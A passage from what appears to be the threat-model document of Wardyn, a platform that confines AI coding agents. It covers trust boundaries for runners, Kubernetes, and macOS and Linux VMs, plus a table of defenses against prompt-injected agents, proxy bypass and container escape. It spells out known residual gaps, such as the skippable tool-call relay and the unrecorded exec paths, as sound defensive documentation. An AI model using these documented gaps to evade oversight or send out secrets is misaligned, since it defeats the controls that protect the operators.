  (`POST /runs/{id}/exec`) is an API route, not part of this boundary, under SSH exec's per-run controls
  ([§4.1](#41-output-masking-and-the-paths-it-does-not-cover)).
- Registered-public-key-only auth on the TCP listener; with `WARDYN_SSH_TICKETS` on, `GET /runs/{id}/ssh` also accepts a redeemed single-use ticket (B9 below). The trust root is the `ssh_public_keys` registry a human writes
  via self-service `/api/v1/me/ssh-keys`,
  - so this boundary is exactly as strong as that registration step and the pre-auth DoS bounds
    ([§4](#4-in-scope-defenses)).
- Once authenticated, a session is bounded by owner-or-admin authorization (residual #15) and runs
  entirely inside B1:
  - shell/exec/sftp/`-L` are bridged into the EXISTING sandbox via the same
    `Runner.Attach`/`ExecStream` calls the browser terminal uses.
- A new front door, not a new back door.

### B12 — Runner host vs. the organisation

- **[0.9, client mode]** A runner, `wardyn-runnerd`, dials out to the organisation and runs its owner's locally placed runs on the laptop's Docker ([design §2.3](../docs/design/0.9/PLAN.md#23-trust-boundaries)).
- The organisation stays the only scheduler, ceiling resolver, credential broker and audit writer. A runner never creates a run, grants, approves or mints.
- **The developer is root on that host.** B1, B2 and L0 hold between the sandbox and the laptop proxy, so they and every other control bind the **agent**, never the developer (residual #69).
- A background task placed on a runner is closed at the organisation's interactive doors (terminal, SSH, interactive exec, attach, web apps, desktop: `AgentRun.BackgroundOnly`). REST exec (`POST /runs/{id}/exec`) stays open to whoever may enter the run, unless its governance profile refuses it (`deny_interactive`, `deny_task_mode_exec`). The developer can still open its sandbox from the host's own Docker, so no runner claims to deny that and none is asked to.
- An admin who may read a run's detail also reads a runner-placed sandbox's file names and resource counts, through a fixed read-only command the runner runs. Entering its terminal stays the run owner's alone.
- **Trust class [0.9.3].** Every claimed runner carries one of `personal` < `managed_device` < `org_cluster` (`RunnerTrustClass`, [`internal/types/runner.go`](../internal/types/runner.go)). It is an administrator's assertion, never the runner's: residual #90.

| Crossing | Guard | Residual |
|---|---|---|
| Runner ↔ organisation stream | TLS to the public URL; a fresh Ed25519 signature per connection; an owner-bound claim | #70 |
| Laptop proxy → organisation internal listener | End-to-end TLS through an opaque relay; run token; `runner_id` binding; a closed relayed-route list | #71 |
| Organisation → laptop (dispatch) | The dispatch-plan classification refuses or strips org-held material | #72 |
| Laptop → organisation (evidence) | The organisation writes every row; the content is `runner_asserted` | #73, #74 |
| An org credential used from a laptop run | `via_org`: the value never leaves the organisation. `runner_resident` (0.9.3): four classes, held in the OS keystore for the run, erased best effort; since 0.9.7 an Azure DevOps minted token, in proxy memory | #75, #76 |
| Delivery policy by runner | A security operator's trust class picks the per-class delivery mode; `via_org` is never trust-gated | #90 |
| Laptop proxy → runnerd (decisions) | TLS pinned to runnerd's key; a key per proxy; runnerd the spool's only writer, sharing no directory with the proxy | #77 |
| Link down | No new run; cached policy and a bounded, fail-closed spool until the lapse | #77 |
| CLI ↔ runnerd (local attach, `WARDYN_ATTACH_LOCAL`, on by default; `off` turns it off) [0.10] | The organisation admits it exactly as a relay attach (same ticket, same checks), then grants it only for the ticket's owner, on that owner's own person runner, over the runner's stream; it keeps the writer lease, the recording and the audit rows, and every ender resets `pty_tee` | #95 |
| A corporate root for the runner's own connection | `--org-ca-file` is trusted for that connection and registration only, never a sandbox mount or run proxy; a uid-and-mode hygiene rule for the trust store adds no reach | #70 |

- B1–B11 are unchanged for a run placed `remote`.

### B13 — Organisation runner vs. its Kubernetes cluster

- **[0.9.3]** An organisation's runner is `wardyn-runnerd serve --substrate k8s`, installed by its own chart ([`deploy/helm/wardyn-runnerd/values.yaml`](../deploy/helm/wardyn-runnerd/values.yaml)) into a cluster the organisation chooses.
- It is **outbound-only**: runnerd dials the organisation as a laptop runner does, and nothing outside the cluster dials in. Its Service is `ClusterIP`, for its own runs' proxies only.
- B12 holds for it, with the organisation's cluster admins in the developer's place: they administer the nodes, Secrets and etcd that hold what a run uses (residual #89).
- **Identity.** A security operator mints a single-use, 72 h token (`POST /runners/org-tokens`, `handleRunnerOrgToken` in [`internal/api/runner_registration.go`](../internal/api/runner_registration.go)), and a human security operator claims it (`POST /runners/{id}/claim-org`, `handleRunnerClaimOrg`).
  - Under `WARDYN_GOVERNANCE_SECOND_HUMAN` the claimer must be a different human from a human minter. An admin-token mint is applied as break-glass, stored `break_glass` with a `governance.change.bypass` row, and never counts as a second human.
  - The row has no owner (`owner_kind` `org`), its trust class is always `org_cluster`, and only an organisation pool offers it (`OrgRunnerCandidates`, [`internal/runnerpool/candidates.go`](../internal/runnerpool/candidates.go)).
- **ServiceAccount isolation.** runnerd runs in its own namespace and places pods in a dedicated runs namespace; boot refuses the two being one. A pod can name only its own namespace's ServiceAccount, and the agent and proxy pods mount no token.
- **NetworkPolicy.** runnerd's own policy denies both ways ([`deploy/helm/wardyn-runnerd/templates/networkpolicy.yaml`](../deploy/helm/wardyn-runnerd/templates/networkpolicy.yaml)).
  - Ingress comes only from its runs namespace's `wardyn.component: proxy` pods, on the relay and sink ports, so an agent pod cannot reach runnerd.
  - Egress goes only to DNS, the API-server ports and the organisation's port. By default the API-server ports reach any address (`apiServer.peers` narrows them), and the organisation rule excludes the private ranges pods use (`egress.orgCIDRs` narrows it further).
  - Agent pods keep egress to their own proxy only; the proxy gains one explicit runnerd peer (`runnerdPeerRules`, [`internal/runner/k8s/sandbox.go`](../internal/runner/k8s/sandbox.go)).
- **Boot refusals** (`k8sRunnerHooks` in [`cmd/wardyn-runnerd/production_k8s.go`](../cmd/wardyn-runnerd/production_k8s.go)).
  - runnerd boots only on an `enforced` egress-canary verdict. `WARDYN_K8S_ALLOW_UNENFORCED_NETPOL` and `WARDYN_K8S_ACK_AMBIENT_DEFAULT_DENY` are refused on a runner (`errRunnerNetPolOverride`).
  - A SelfSubjectAccessReview that finds a missing verb refuses boot (`CheckRunnerAccess`), and so do another runner's objects in the runs namespace (`CheckForeignObjects`). `pods: watch` is the one granted verb the review does not ask for: without it the pod waits poll and runnerd starts.
  - **`pods: watch`** (runnerd's own role, and the server's role for runs it places itself). One watch per runs namespace, label-selected to Wardyn's own pods, rings a pod wait when one of them changes; the wait then reads the pod with `get` or `list` and decides on that read. The label selector is the client's, not RBAC's, so the verb reaches every pod in the runs namespace, as `pods: list` already does: it adds a live stream of the same pod specs and statuses and no new object kind. It is a doorbell only, so a missed or refused watch makes the waits poll on their own interval and never changes an answer. A Role written by hand without it loses only that promptness (wardynd logs one warning per namespace), and the refusal is retried until the Role is fixed.
  - A schedulable node of the runner's architecture whose kubelet is below 1.31 refuses boot, named (`kubelet_below_floor`, `CheckKubeletFloor`).
  - A cluster that rewrites a pod's source address toward the relay Service refuses boot (`relay_source_rewritten`, `ProbeRelaySource`).
- **Hard deny.** Every run's proxy refuses `svc`, the cluster domain, the relay address, runnerd's pod IP, the API server addresses the chart reads at `helm install` and `helm upgrade` (a `helm template` render adds none), and any CIDRs in `egress.hardDenyCIDRs`, which is empty by default: set it to the cluster's pod and service CIDRs. It checks the name and every resolved address before `internal_hosts` lifts anything (`NewHardDeny`, [`internal/runner/k8s/hard_deny.go`](../internal/runner/k8s/hard_deny.go)). A run on an organisation runner reaches no in-cluster service inside that denied set. With the runner's own `--upstream-proxy`, a name the run's proxy cannot resolve gets only the name and suffix check and goes to that proxy by name, so keep that proxy outside the cluster ([k8s-runners.md](../docs/operations/k8s-runners.md#in-cluster-services-are-unreachable)).
- **Terminal self-lapse.** The proxy is closed until its first renew and lapses for good at the last renew's send time plus the run-token TTL (`selfLapseTTL`, [`internal/egress/proxy/self_lapse.go`](../internal/egress/proxy/self_lapse.go)). Its pod is never restarted, and both pods carry a deadline (`sandbox.maxPodLifetime`, `168h` by default).

| Crossing | Guard | Residual |
|---|---|---|
| runnerd ↔ organisation | B12's stream and claim; the claim is a human security operator's | #89 |
| Proxy pod → runnerd | Ingress from proxy pods only; the relay admits only a live, unfenced proxy pod's address; the decision sink needs a per-run key (`DecisionSink`) | #89 |
| Agent pod → runnerd, API server, in-cluster services | Egress to its own proxy only, then the proxy's hard deny | #89 |
| Cluster admins → run material | None: choosing `org_cluster` trusts them | #89 |


### B13a — Agent-sandbox controller vs. run

- **[0.10, off by default]** With `k8s.agentSandbox.enabled`, a controller outside Wardyn creates each run's agent pod from a `Sandbox` ([setup and limits](../docs/operations/kubernetes-agent-sandbox.md)). Off by default; off renders no RBAC, policy or env for it.
- A scheduling gate (`wardyn.dev/verify`) holds the pod. Wardynd reads it back and removes the gate only if it matches what Wardyn asked for.
- The gate holds unless the controller or an admission hook removes it. Two admission policies now cover the create and the gate removal, only as far as the controller's identity and wardynd's are configured right.
- A pod read back without its gate is refused and torn down with "may have started", never "nothing ran".
- **[0.10, experimental]** With `k8s.agentSandbox.keep.enabled`, wardynd also holds Service and EndpointSlice verbs in the runs namespace, and a kept run is revived from its `Sandbox`. At revive, wardynd reads the held pod back against the Sandbox's stored template, not against a pod it has just built. It refuses a Sandbox whose spec was edited, or whose UID is not the one wardynd recorded on the run's EndpointSlice when it made the Sandbox. Anyone who can create `sandboxes` and write `endpointslices` in the runs namespace can defeat that record ([keep and revive](../docs/operations/kubernetes-agent-sandbox.md#keep-and-revive)).
- What backs these claims is the cases of the `conformance-k8s-agent-sandbox` CI job, which is new and not a required check. Treat them as true only while that job is green on the release you run.

| Crossing | Guard | Residual |
|---|---|---|
| Controller → every run's pod (widening 1) | The controller's ClusterRole can create any pod in any namespace; Pod Security Admission still applies. Install the core controller only. | Turning it on trusts that controller with each run's pod. Image swap before the gate is removed is caught by the read-back; a swap afterwards is caught at the next Status read |
| wardynd → pods (widening 2) | `pods: patch` in the runs namespace, to remove the gate; the patch carries the pod's UID and resourceVersion | Small: wardynd already creates and deletes pods there |
| Anyone with write on `sandboxes` → run confinement (widening 3) | wardynd holds no patch or update on Sandboxes; the admission policies; nobody else may write `sandboxes` in the runs namespace | A label edit on a Sandbox is copied onto the live pod and un-selects it from its NetworkPolicy. Status checks the labels at each read, not continuously |
| Read-back vs. later change | The read-back proves the pod at start; the Status read catches a replaced pod, a returned gate, a missing label or a changed image at its next read | Nothing proves the pod between reads. A real controller rewrite, Kata, other versions and the chart's Role end to end are untested |

### B13b — Platform-created pod vs. run

- **[0.12, off by default]** With `k8s.adoption.namespaces`, a pod a platform's own controller creates in a governed namespace is held at admission, checked against a run the caller created first, and released only if it matches ([setup and limits](../docs/operations/kubernetes-adopted-pods.md)). Off by default; off renders no policy, Role or env for it.
- **Four admission policies** bind to each governed namespace by name, with `failurePolicy` Fail. They name two identities: wardynd's ServiceAccount, which alone may remove the gate and change a NetworkPolicy, and, for the namespace canary only, wardynd creating a pod labelled `wardyn.component=canary`. They hold only as far as those identities are configured right.
  - **Create:** a pod needs the gate `wardyn.dev/adopt`, the three run labels, a ticket annotation and no node.
  - **Gate removal:** only wardynd, and in an update that changes nothing else and keeps every other gate.
  - **Released pod:** labels, `wardyn.dev/` annotations, network attachment annotations and images are frozen; an ephemeral container or a resize is refused for every pod.
  - **NetworkPolicy:** only wardynd writes one, so a policy another party adds cannot open egress past the run's proxy.
- **The ticket.** The run's one-time ticket is 32 random bytes, answered once at create. Wardyn keeps its SHA-256 only, compared in constant time. It binds one pod to one run, and a second pod with the same ticket fails the run.
- **The checks.** Wardyn reads the pod's own fields against the run's declared containers, images and sizes, and refuses host namespaces, Secrets, device claims, secondary networks, volume kinds beyond a short list and privilege. It reads the namespace's Pod Security level, policies, NetworkPolicies and canary again at release.
- **Release by wardynd only.** The release is one patch that removes only the adoption gate, and tests the pod's UID, resourceVersion and gate list. Wardyn writes nothing into the pod, and puts no credential in it: a run with a credential grant is refused.
- **Teardown order.** The run's pods are deleted and waited on first, then its ConfigMaps, then its NetworkPolicy, so no pod is left without the policy that selects it. A kill reaches the same teardown.
- What backs these claims is the cases of the `conformance-k8s-agent-sandbox` CI job named in [What is claimed](../docs/operations/kubernetes-adopted-pods.md#what-is-claimed): the admission decisions, readiness, an end-to-end run and a refused pod, against a real API server and CNI. The job is not a required check. Treat the claims as true only while it is green on the release you run.

| Crossing | Guard | Residual |
|---|---|---|
| Platform's controller → the pod it creates | The create policy holds every pod at the gate until Wardyn has checked it against the run | While wardynd is down or the namespace is not ready, no new pod there can start. This is accepted. A running pod keeps running |
| Platform → the released pod | The released-pod policy freezes labels, annotations and images; the ephemeral container and resize are refused | Anyone with `pods/exec`, `pods/attach` or `pods/portforward` there acts inside the pod. Wardyn does not see or record it |
| Anyone → the pod's egress | A default-deny NetworkPolicy plus the run's own, written and kept by wardynd alone | Cluster-wide allow policies (Cilium, Calico, AdminNetworkPolicy `Allow`) are not checked. A policy of another network plugin is unknown |
| Cluster admin → the policies | Readiness re-reads the four policies and bindings every 30 seconds and takes the namespace out of service on a gap | A cluster administrator can edit or delete them. Narrowing `matchConditions` are not read |

### B14 — macOS VM guest vs. the Mac that runs it

<picture><source media="(prefers-color-scheme: dark)" srcset="../docs/img/macos-vm-run-dark.svg"><img src="../docs/img/macos-vm-run.svg" alt="A macOS VM run: the runner, one helper per VM, the run's socket folder, and Docker's relay and proxy as the guest's only way out."></picture>

- **[0.10, off by default]** A run with `machine_kind: macos_vm` is a macOS guest under Apple's Virtualization framework on a company-managed Mac ([`docs/operations/macos-vms.md`](../docs/operations/macos-vms.md)). B12 holds for it: the Mac's person is root there, and no control binds them.
- **The boundary is Apple's hypervisor.** The guest's only NIC is wired to the run's own relay and proxy in Docker, with no NAT device. Egress, recording, the clipboard rules and audit are enforced outside the guest.
- **What the guest can reach in our code.** Four bounded inputs: the guest agent session, the network bridge's frames, a strict RFB shim that ends the session on any server message it does not know, and a DHCP responder that answers one fixed lease. The helper runs as the logged-in user, never root, with one virtualization entitlement.
- **Inside the guest.** The agent is a standard user, not an admin. The setup account and its random password stay in every run's guest. The base's folder keeps the password in a file only the Mac's user can read, for `edit-base`; a run's copy doesn't get it. Remote Login is proved off on a live guest before the base is published. Nothing here relies on the guest's own protections. Full Disk Access for the guest agent lifts macOS privacy prompts for every process a run starts inside the guest; POSIX permissions still apply, and the guest is a per-run clone.
- **Editing a base.** Rechecking the base's accounts and Remote Login detects a change but can't prevent one: whoever has admin rights on the host Mac can alter the base.
- **Screen lock.** The guest signs in as `agent` on its own, and each run's guest agent tries to turn that account's screen lock off before the run's first agent process (`ScreenLock` in [`internal/vm/guestagent/macos_screenlock.go`](../internal/vm/guestagent/macos_screenlock.go)). A step that fails is logged and the run starts anyway, so the screen may stay locked. The guest has no console of its own. Its screen is reached only through the helper: by whoever holds the run's desktop ticket at the organisation's gateway, or in an attended window on the Mac.
- **Profiles.** A profile installed in `edit-base`, with its payload, stays in the base's System keychain or configuration, where any admin in the guest can reach it, and blocks of the deleted staged files may survive on the base image.
- **A person's drive.** A person's disk drive on a Mac is a Mac OS Extended disk image in the runner login's Application Support/Wardyn/macos-vm.noindex/drives. The guest does not encrypt it: its file permissions (that login only) protect it, and the Mac's own disk encryption does too when FileVault is on. It is readable by that macOS login and by root on the Mac, and kept until `reclaim_drive` deletes it on that Mac (a Mac no longer registered keeps the image); a run's VM attaches it only while it holds the drive's lock.
- **Kept machine.** Where an admin turns on `macos_vm.allow_kept_machines`, a person's macOS VM can stay on their own Mac between runs ([`docs/operations/macos-vms.md`](../docs/operations/macos-vms.md#keeping-the-machine)). Its disk is a folder under the runner login, readable by that login and by root, so B12 holds: the Mac's person can copy it.
  - **What is on it.** The person's own files and sign-ins, and what every copy of the base holds, including the `agent` account's password in `/etc/kcpassword`. That password opens the keychain, so the Mac's file permissions and FileVault are the only guard on the sign-ins.
  - **No Wardyn secret.** A kept machine is refused any secret that would live inside it: environment and file secrets, SSH keys and a resident git token. A run's Wardyn-delivered files, proxy certificate, credential placeholders, tool routes and desktop password are scrubbed at a normal stop and again at every start, before the run's setup. After a crash, a kill or a restart they stay until the next start. None is a live credential.
  - **The certificate's trust.** macOS may refuse to remove a run certificate's trust without a person. The scrub then reports a failure listing the fingerprint, keeps its record, and tries again at the next start.
  - **What carries forward.** Whatever ran in the machine, including anything an agent installed. The next run's network, proxy, recording and walls bind it as they bind any run. Harness walls inside the guest bind only the pinned harness. A fresh start, a delete, or a kill of its run by someone other than its owner removes it.
  - **Offline.** A Mac that never runs its runner again keeps its machines. The runner enforces each machine's expiry date itself, but only while it runs.
  - **Update window.** A resume updates the machine's tools first, booting its disk outside a run on the prep network. That network reaches only Apple's software-update hosts on port 443, with no credential, and exists until the update's helper exits.
  - **Deleted files.** Deleting a file does not erase its blocks. Copies may stay in the disk file until the machine is deleted, and in the Mac's local snapshots and backups after that.
- **Attended window.** Where an admin turns on `macos_vm.allow_attended_window`, the person who created a run and registered its Mac's runner can open a window onto the guest's display on that Mac. The server grants it only for the run's own person (not a service identity, a delegated token or an operator-owned run) on a human-attended Mac, and only when the run's recording level is not Screen and actions: a window is not recorded. The grant, each refusal and each close are audit rows, and a 30 second re-check ends the window on any refusal or any check it cannot make. The runner reports a window it did not grant, and the server audits that. While a window is open, the run's browser desktop is view only. The grant is per server replica, so an install with several replicas needs a single replica or sticky runner routing. A person at the Mac can still see everything the guest shows.
- **Managed-Mac gate.** The run is placed only on a runner whose trust class is `managed_device` and whose posture says `mdm_managed` from the MDM's file. Both are assertions, and no device-certificate check exists yet (residuals #90 and #96).
- **Licence and image.** The guest comes only from Apple's restore image, on the Mac that uses it. No macOS image is in a release, a registry or the organisation.

| Crossing | Guard | Residual |
|---|---|---|
| Guest ↔ Mac network | One FileHandle NIC to the run's relay and proxy; no NAT; stage-one preparation has no egress at all. The guest's connection to the proxy itself (`HTTPS_PROXY`) goes unchanged to the agent port and is decided as a container's, with no TLS server-name check. The relay's own requests use a separate proxy port the guest cannot open | #96 |
| Guest agent ↔ runner | Guest-initiated vsock, which the VM's own `wardyn-macvm` helper joins to `agent.sock` for the runner to dial; the same session parser as Linux VMs | #96 |
| Desktop ↔ gateway | A runner-side RFB shim on a socket only the helper reaches; the existing ticket, clipboard filter and recording. The recording is of what the runner relays, so the person's own runner can alter the frames. Frames are never secret-masked (masking runs on terminal bytes): a secret the desktop shows is in the recording, and Review says so. A task run's agent output cast is masked, and where the masker cannot vouch for bytes it drops them and marks the cast incomplete (`mask_gap`): the gap is marked, not filled. The shim socket is mode `0700`, so any process under the runner's own login on the Mac can reach it | #96 |
| Window ↔ the Mac's display | A grant for the run's own person on their own runner's Mac, re-checked every 30 seconds, one window per run, the browser desktop view only beside it, an ungranted window audited; unrecorded by design | #96 |
| Other local accounts ↔ the VM ledger | A root-owned, sticky ledger: it can deny service, never admit past the cap | #96 |
| Other local accounts ↔ a run's sockets | A login-made `0700` folder under a root-owned sticky parent, checked on every use: a planted name denies that login's VMs, never access | #96 |
| Guest secrets ↔ the Mac's volume | The run's clone disk is deleted at the end, which is not secure erasure | #96 |
| A person's drive ↔ the Mac's volume | A Mac OS Extended disk image under the runner login's folder, locked to one run at a time | #96 |
| A kept machine ↔ the Mac's volume | A person's own disk under the runner login, with no secret Wardyn delivered: such secrets are refused, and the run's files are scrubbed at each stop and start. FileVault and file permissions guard the sign-ins on it. Its tools update runs on the prep network, which reaches only Apple's update hosts on port 443 | #96 |

### B15 — Linux VM guest vs. the runner host

- **[0.10, off by default]** A run with `machine_kind: linux_vm` is a Linux guest under QEMU/KVM, on a runner that sets `WARDYN_RUNNER_LINUX_VM=1` ([`docs/operations/linux-vm-sandboxes.md`](../docs/operations/linux-vm-sandboxes.md)). B12 holds for a person's own runner.
- **Docker.** QEMU runs in an unprivileged container that is the run's agent container, with `/dev/kvm` and its group, as the runner's user and never root (`vmUser` in [`internal/runner/docker/vm_probe.go`](../internal/runner/docker/vm_probe.go)).
- **Kubernetes.** The VM is the run's pod under the `CC3` RuntimeClass, so that class's runtime is the boundary. The runner checks the class exists, not that it boots a guest kernel. The pod's network, proxy and Secret are a container run's.
- **Recorded class.** The runner treats the VM as the `CC3` family, but the run keeps the `confinement_class` it asked for. The machine is recorded in `vm_machine`.

| Crossing | Guard | Limit |
|---|---|---|
| Guest ↔ network (Docker) | QEMU's only link is the network relay (`wardyn-vmnet`, in the proxy image), which hands connections to allowed hosts to the run's proxy | A connection to the proxy itself passes unchanged and is checked as a container's is |
| Guest agent ↔ runner | One host session at a time on a virtio-serial port (`ServePort` in [`internal/vm/guestagent/port_linux.go`](../internal/vm/guestagent/port_linux.go)). A terminal or command fails when the runner cannot tell whether a run is a VM | After the guest agent restarts, it refuses new terminals and commands (`errRestarted`); only a new run recovers |
| Shared folders ↔ the host | The folders a container on this runner would get, one unprivileged `virtiofsd` container each; no other host folder is shared | A guest write lands as the runner's user. A hard link planted inside a folder reads and writes through to its target |
| Guest memory ↔ the host's disk | The guest has no swap (`CheckNoSwap`), so its sign-in store stays in guest memory | QEMU does not lock guest memory, so the host may page it, sign-ins included, to its swap or hibernation file |

---

## 4. In-Scope Defenses

- These attack classes are **defended by design**.
- Where a mitigation has a residual or bypass class, it is noted and also listed in
  [§5](#5-out-of-scope--published-residual-risks).

| Layer | Mechanism | What it stops |
|---|---|---|
| L0 structural 🟢 **[shipped]** | Per-run Docker network with no route off the host and no address on it: internal, gateway mode `isolated`, IPv6 off, Docker Engine 28.0.0 or later. The only off-host path is the wardyn-proxy sidecar | `HTTP_PROXY` env-var bypass class (no route exists to bypass to); direct IP egress |
| L1 default-deny 🟢 **[shipped on Kubernetes]** / 🟡 **[Docker planned]** | Kubernetes NetworkPolicy default-deny proven by a boot canary; the Docker form is planned: [detail](#l1-default-deny). | Non-HTTP raw-socket tunnels that never reach the proxy process; extends "no route but the proxy" to Kubernetes. Depth ATOP the metadata/link-local guard L2 already enforces — the metadata block does not wait on L1 |
| L2 wardyn-proxy 🟢 **[shipped]** | Allowlist, approval, injection and the unconditional loopback/multicast/metadata guard: [detail](#l2-wardyn-proxy). | L7 exfil to unlisted domains; token leakage into sandbox; metadata-server theft and DNS-rebinding, including under `allow_all_egress` |
| L3 MCP gateway 🟡 **[partial]** | Per-tool-call approval and logging **[shipped]**: `tool_rules` resolved proxy-side (`decideByToolRules`) plus the in-sandbox `cmd/wardyn-toolgate` relay, every outcome on the decision log. A remote MCP tool set to `approve_each` is held at the MCP broker for a person's yes on each call **[shipped]**. Other tools' call egress is not mediated (B3) | The shipped half stops a gated tool call the operator's rules refuse, and records the rest. An `approve_each` tool is gated at the broker whatever process calls it. Tools outside the attached remote servers rely on the cooperative relay; skipping that relay avoids its gate (B3) |

- L0 residual (Docker): a run started before the Docker Engine 28.0.0 change, or under `WARDYN_ALLOW_HOST_REACHABLE_RUN_NETWORK=1`, can reach services on the Docker host ([run networks](../docs/OPERATIONS.md#docker-host-run-networks)).
- Four egress layers stack outward: L0 structural confinement (Docker) and the L2 proxy carry
  enforcement on every path, L1 is shipped on Kubernetes (canary-proven NetworkPolicy; the Docker
  nftables form remains planned).
- And L3 is partial — it enforces `deny` and `approve_each` for remote MCP servers attached through the proxy, and the rest of its decision half is cooperative.

**Substrate delta: Docker (L0) vs Kubernetes (L1).**

- Docker's guarantee is *absence of route*: the per-run network has no route off the host and no address on it.
- Kubernetes pods always get a routable network, so a k8s substrate can only offer L1: a
  `NetworkPolicy` default-deny *packet filter*, enforced by the cluster's CNI.
- A filter is only as trustworthy as its enforcer, and CNIs are known to silently no-op
  `NetworkPolicy` for some rule shapes —
  - so a two-phase canary runs once at boot, in a throwaway pod, not in any sandbox's netns.
  - Phase A applies no policy and phase B applies an empty-egress deny-all; both dial the API server.
  - The substrate **refuses to boot — fail closed, advertising no Confinement Class** — if the phases disagree.
  - It proves that one eligible node enforces an empty-egress deny-all at boot.
  - It does not prove the other nodes, a CNI that breaks later, an ambient allow-all policy added after boot, or the allow and `ipBlock` except shapes (the proxy-reachability allow and the metadata exclusion).
  - Those shapes depend on the CNI and stay a residual.
- That is the honest `NetworkPolicy` bool on `substrate.ClassSupport`: proven by the canary, never
  claimed because a policy object was applied.

**Two operator overrides boot past that refusal, and a deployment that sets one
is not the deployment described above.**

- `WARDYN_K8S_ALLOW_UNENFORCED_NETPOL=1` proceeds after the canary PROVED the CNI does not enforce
  NetworkPolicy — the driver's own boot warning is the honest reading of what that costs: "every
  sandbox this substrate creates has UNCONFINED egress".
- `WARDYN_K8S_ACK_AMBIENT_DEFAULT_DENY=1` proceeds when phase A failed in the shape a
  platform-applied ambient default-deny produces.
- Phase B (the test that would actually prove Wardyn's own policy binds) is then SKIPPED rather
  than run for show, so the result is an acknowledgment, not proof.
- Neither override is silent: each logs an unmissable boot warning, and each is graded on the
  setup checklist's `k8s_egress_containment` row — `fail` for the first, `warn` ("acknowledged,
  not proven") for the second, never `ok`.
- They are listed with the other overrides in
  [§5's "Operator overrides that boot past a fail-closed gate"](#operator-overrides-that-boot-past-a-fail-closed-gate).

| Attack | Defense | Load-bearing layers |
|---|---|---|
| Prompt-injected agent reads resident secrets | Credentials stay out of the sandbox wherever Wardyn can broker them, with a named, bounded exception list — **[§5.1a](#51a-llm-egress-content-inspection--the-honest-claims-contract) is the complete set**. | B1, B2, B4 |
| | Every other credential is late-bound via the broker and injected proxy-side. Output masking **[shipped]**, with named unmasked paths (screen recordings, the `-out-dir` fallback, SSH exec/SFTP/direct-tcpip, REST exec) and a registry shared through Postgres that fails closed — [§4.1](#41-output-masking-and-the-paths-it-does-not-cover) | |
| Env-var proxy bypass (documented industry bypass class) | Designed out at L0: the run's network has no route off the host, so ignoring the compatibility-only `HTTP_PROXY`/`HTTPS_PROXY` reaches no route. **[shipped]** | L0, B2 |
| Direct-IP / non-HTTP / metadata-server (169.254.169.254) egress | Closed twice over, independently: **L0 [shipped]** (no off-host route at all) and **L2 [shipped]**'s unconditional IP guard, which runs AFTER the policy verdict so `allow_all_egress` cannot pass it — [§4.2](#42-the-unconditional-ip-guard-and-its-two-admin-authored-exceptions). | L0, L2 (L1 adds depth) |
| | L1 🟢 **[shipped on Kubernetes]**, 🟡 **[Docker planned]**, adds depth; the metadata block does not wait on it | |
| MCP/tool-call egress that bypasses the network proxy | Caught at L3, a separate tool-call gateway plane (the documented MCP-blind-firewall class designed out). 🟡 **[partial]**: operator-authored `tool_rules` resolved proxy-side by `decideByToolRules`, the in-sandbox `cmd/wardyn-toolgate` relay, and a `tool_call` approval for anything on `hold`; for a remote MCP server attached through the proxy, the broker also refuses a `deny` call and holds an `approve_each` call. | L3, B3 |
| | But the relay is cooperative, so for a tool that is not an attached remote MCP server the class stays open below L2. | |
| Sandbox writing into the control plane through the brokered approvals route | An inbound write surface from inside B1, bounded in shape but not in volume: [detail](#sandbox-writing-into-the-control-plane-through-the-brokered-approvals-route). | B1, B5, AU |
| Container-runtime escape via known runc/containerd CVE classes | Hardened-runc floor on Docker (cap-drop ALL, no-new-privileges, tmpfs, RuntimeDefault seccomp — never `unconfined` — host-gated AppArmor) and container-level PSS hardening on every Kubernetes pod (`baseSecurityContext`, [`internal/runner/k8s/naming.go`](../internal/runner/k8s/naming.go)) **[shipped]**. | CC2, L0 |
| | No hostPath is shipped by construction; userns (`hostUsers:false`) is an opt-in (`k8s.userNamespaces.enabled`, CC1 only, boot-probed) the project has not live-qualified — [section 7](#7-confinement-class-claims) CC1 states the full posture. | |
| | CC2 (gVisor) interposes a userspace kernel where `runsc` is present. | |
| | The shipped policy floor is CC1 (`min_confinement_class` in [`examples/policies/default.json`](../examples/policies/default.json)); an unspecified run resolves to the strongest class the runner advertises at or above it (`strongestAdvertisedAtOrAbove`, [`internal/api/runs_policy.go`](../internal/api/runs_policy.go); residual 47). | |
| | On a CC1-only host, the hardened-runc floor plus L0 is the only shipped mitigation. | |
| Syscall-surface kernel attacks | In scope at CC2 (gVisor userspace kernel interception) and CC3 (Kata hardware-virt boundary) for adversarial workloads. | CC2, CC3 |
| | The shipped policy floor is CC1 (`min_confinement_class` in [`examples/policies/default.json`](../examples/policies/default.json)); an unspecified run resolves to the strongest class the runner advertises at or above it (`strongestAdvertisedAtOrAbove`, [`internal/api/runs_policy.go`](../internal/api/runs_policy.go); residual 47). | |
| Host-side RCE at image-wrap time from a hostile BYOI base (`ONBUILD` triggers) | A `FROM` fires `ONBUILD` triggers baked into the base — the one way a base's content reaches the host *before* confinement exists. | B1 |
| | Docker offers no flag to suppress them, so the base is preflighted (`ImageInspect`) and the wrap **refused** if it declares any (`assertWrapSafeBase`), on the BYOI and devcontainer paths. | |
| | Wardyn pulls the base itself rather than via `PullParent`, so the wrap builds `FROM` the exact image inspected **[shipped]**. Wrapping is not vetting — residual #13 states what stays open. | |
| Over-broad or replayed minted credentials | Down-scoped at mint (repo + permission, 1h TTL) **[shipped]** — a GitHub App INSTALLATION token, so the scope is the repository set and the permission clamp `MintInstallationToken` sends, and nothing else. | B4, B5, ID |
| | GitHub's endpoint takes no audience or resource indicator, so this credential is not audience-bound (the RFC 8707 discipline in Wardyn is the per-run IDENTITY token's, `internal/identity`, which is a different credential). | |
| | Kill-switch cascade on run end **[shipped]**; bot-branch-only push confinement **[shipped, default-on]** ([`internal/egress/proxy/git_broker.go`](../internal/egress/proxy/git_broker.go)). Endpoint deny, lane exclusivity and the `VerifyRefRuleset` gate: asset #4. Token-side confinement is read-verifiable and gateable, never created by Wardyn. | |
| Confused-deputy against the token broker | Callers authenticated by their run's identity token; egress allowlist and injection-rule registration are separate capabilities. | B4 |
| Insider hiding behind agent identity | The run identity token carries `sub` (the person), `act` (the run's SPIFFE ID) and `sponsor`; the agent never replaces the human in the chain — it is added to it. An audit row names one actor and its run (`run_id`), so who is behind an agent's row is that run's `created_by` ([ARCHITECTURE.md](../ARCHITECTURE.md#security-invariants), item 4). A run's commits name that creator as author and the run as committer by default; code in the sandbox can change both. An outside service is not covered: with a person's own credential (an Azure DevOps credential in any `token_mode`, a Claude sign-in token, a pasted token) it records the person as the actor, and cannot tell the agent's actions from theirs. A GitHub App installation token names the app instead. | AU, ID |
